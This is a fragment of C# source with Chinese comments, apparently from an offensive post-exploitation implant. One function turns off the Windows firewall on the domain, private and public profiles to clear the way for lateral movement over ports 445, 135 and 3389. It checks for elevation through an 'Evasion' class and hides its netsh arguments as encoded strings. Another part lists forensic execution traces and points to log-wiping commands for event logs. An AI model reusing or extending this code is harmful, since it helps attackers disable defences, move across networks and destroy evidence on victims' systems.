                    sb.AppendLine("PSReadline: [FAIL] " + ex.GetType().Name + ": " + ex.Message);
                }
            }

            sb.AppendLine("");
            sb.AppendLine("说明：这三处是「文件被执行过」的静态证据。");
            sb.AppendLine("      内存中的执行痕迹、EDR 自己的日志不在此列，");
            sb.AppendLine("      要一并处理请用 etwall + clean target=eventlog。");
            return sb.ToString();
        }

        // ================================================= ⑤ 防火墙开关 ==
        /// <summary>
        /// 一次性关掉三个配置文件（域/专用/公用）的防火墙。
        /// 内网横向时 445/135/3389 被拦最常见的原因就是它。
        /// action=status 只看不改。
        /// </summary>
        public static string Y5(string action)
        {
            var sb = new StringBuilder();
            string netsh = SysExe(D(YjStringsForensics.K28));

            if (action == "status" || action.Length == 0)
            {
                sb.AppendLine("===== 防火墙状态 =====");
                sb.AppendLine(Util.RunCapture(netsh, "advfirewall show allprofiles state", 15000));
                return sb.ToString();
            }

            if (!Evasion.IsElv())
            {
                sb.AppendLine("===== 防火墙 " + (action == "on" ? "开启" : "关闭") + " =====");
                sb.AppendLine("需要管理员权限（netsh advfirewall 写的是 HKLM\\SYSTEM 下的策略）");
                sb.AppendLine("");
                sb.AppendLine("当前状态（只读）：");
                sb.AppendLine(Util.RunCapture(netsh, "advfirewall show allprofiles state", 15000));
                return sb.ToString();
            }

            bool on = (action == "on");
            sb.AppendLine("===== 防火墙 " + (on ? "开启" : "关闭") + " =====");
            sb.AppendLine(Util.RunCapture(netsh,
                on ? D(YjStringsForensics.K30) : D(YjStringsForensics.K29), 20000));
            sb.AppendLine("---- 结果 ----");
            sb.AppendLine(Util.RunCapture(netsh, "advfirewall show allprofiles state", 15000));
            if (!on)
                sb.AppendLine("提示：域控下发的组策略会在下次刷新时重新打开防火墙。");
            return sb.ToString();
        }
    }
}
